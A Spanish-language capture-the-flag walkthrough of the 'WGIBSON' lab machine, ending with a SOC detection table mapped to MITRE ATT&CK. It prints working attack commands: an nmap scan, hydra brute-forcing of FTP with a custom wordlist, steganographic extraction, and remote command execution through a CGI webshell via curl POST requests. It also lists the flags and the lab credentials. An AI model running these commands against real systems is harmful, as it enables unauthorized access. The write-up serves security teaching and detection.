# 🧪 Laboratorio CTF: Escape Room 1 - WGIBSON

Walkthrough técnico de un reto de pentesting (5 flags) y traducción de cada fase a posibles detecciones desde un SOC.

## 🎯 Contexto
* **Entorno:** Máquina virtual vulnerable (WGIBSON) en red local.
* **Atacante:** Kali Linux.
* **Herramientas usadas:** `nmap`, `nc`, `curl`, `hydra`, `lynx`, `grep`, `binwalk`, `dd`, `steghide`/`unzip`, `pdftotext`.

## 1. Reconocimiento

### Descubrimiento de host y escaneo de puertos
~~~bash
sudo nmap -sn 192.168.143.0/24
sudo nmap -p- -sC -sV <IP> -oN nmap_inicial.txt
~~~
* **Resultado:** Puertos abiertos `21/tcp` (FTP) y `80/tcp` (HTTP).

## 2. Enumeración de servicios

### Banner Grabbing en FTP (Bandera 1)
~~~bash
nc -nv <IP> 21
~~~
* **Hallazgo:** Mensaje de bienvenida con la Bandera 1 (`DHI3OTU2`).

### Enumeración web con `robots.txt` (Bandera 2)
~~~bash
curl -s -i http://<IP>/robots.txt
~~~
* **Hallazgo:** Bandera 2 (`ZVM9GJT5`) y pista hacia `hosaka.php`.

### Inspección de ruta oculta (Bandera 3)
~~~bash
curl -s -i http://<IP>/hosaka.php
~~~
* **Hallazgo:** Bandera 3 (`LEO5NET9`) en comentarios HTML y pista de contraseña.

## 3. Explotación FTP y Esteganografía (Bandera 4)

### Diccionario personalizado desde la web
~~~bash
wget http://<IP>/img/sospechosos_0{0..4}.png
lynx -dump -nolist http://<IP> > texto_web.txt
grep -oE '[a-zA-Z]{5,}' texto_web.txt | sort -u > diccionario.txt
~~~
* **Hallazgo:** La palabra clave `vasija` aparece en el contexto web.

### Fuerza bruta FTP con Hydra
~~~bash
hydra -l Armitage -P diccionario.txt ftp://<IP> -t 4 -V -f
~~~
* **Hallazgo:** Credenciales válidas `Armitage:vasija`.

### Extracción de esteganografía
~~~bash
ftp <IP>
# get stegonante.jpg
binwalk stegonante.jpg
dd if=stegonante.jpg of=flag.zip bs=1 skip=16226
unzip flag.zip
pdftotext flag.pdf -
~~~
* **Hallazgo:** Bandera 4 (`ASI0MOV3`) y pista hacia `/cgi-bin/neuromante.cgi`.

## 4. Explotación Web (RCE) y Post-Explotación (Bandera 5)

### Identificación de WebShell
~~~bash
curl -i http://<IP>/cgi-bin/neuromante.cgi
~~~

### Confirmación de RCE
~~~bash
curl -s -X POST -d "action=execute&command=id" http://<IP>/cgi-bin/neuromante.cgi | grep "uid="
~~~
* **Hallazgo:** Ejecución de comandos como `www-data`.

### Búsqueda y lectura de la Bandera 5
~~~bash
curl -s -X POST -d "action=execute&command=find / -name 'flag' -type f 2>/dev/null" http://<IP>/cgi-bin/neuromante.cgi | grep "output-text"
curl -s -X POST -d "action=execute&command=cat /home/Case/.flag" http://<IP>/cgi-bin/neuromante.cgi | sed 's/<[^>]*>//g'
~~~
* **Hallazgo:** Bandera 5 (`THE6END0`).

## 🧠 Lecciones técnicas
* **Revisar texto plano y código fuente:** `robots.txt`, comentarios HTML y banners sueltan mucha información.
* **Filtrar salida:** `grep` y tuberías (`|`) son imprescindibles cuando las respuestas vienen en HTML.
* **Diccionarios a medida:** Extraer palabras del propio contexto suele ser más efectivo que usar listas genéricas.
* **Esteganografía básica:** `binwalk` + `dd` permiten detectar y extraer archivos embebidos en imágenes.

## 🛡️ Perspectiva Blue Team / SOC

| Fase del ataque | Qué vería en logs un analista | Detección / MITRE ATT&CK |
| :--- | :--- | :--- |
| Escaneo de puertos (`nmap`) | Ráfagas de conexiones SYN a múltiples puertos en segundos. | Alertas de IDS/firewall. T1046 |
| Banner grabbing FTP (`nc`) | Conexión corta al puerto 21 sin autenticación completa. | Logs de FTP / firewall. T1046 |
| Enumeración web (`robots.txt`, `.php`) | Peticiones `GET` a rutas poco comunes con códigos `200`. | Logs de servidor web (Access log). T1083 |
| Fuerza bruta FTP (`hydra`) | Múltiples fallos de autenticación seguidos desde una misma IP. | Detección de fuerza bruta en FTP. T1110 |
| Descarga de imagen y análisis | Transferencia de archivos desde FTP interno. | Logs FTP / proxy. T1005 |
| WebShell y RCE (`POST` a `.cgi`) | Peticiones `POST` repetidas a `/cgi-bin/neuromante.cgi` y ejecución de procesos hijos desde `www-data` (`id`, `find`, `cat`). | Alertas de WAF/EDR por ejecución de comandos en servidor web. T1190 / T1505.003 |
| Enumeración de archivos (`find /`) | Procesos de búsqueda masiva desde la cuenta del servidor web. | EDR/Sysmon: proceso hijo `find` lanzado por `www-data`. T1083 |

> **Conclusión defensiva:** Un servidor web expuesto con un `.cgi` que acepta parámetros `action=execute&command=...` es un RCE directo. La mitigación pasa por validar y sanear entradas, no exponer paneles administrativos sin autenticación fuerte y monitorizar procesos hijos lanzados por usuarios de servicio web (`www-data`, `wwwrun`, `IIS AppPool`).
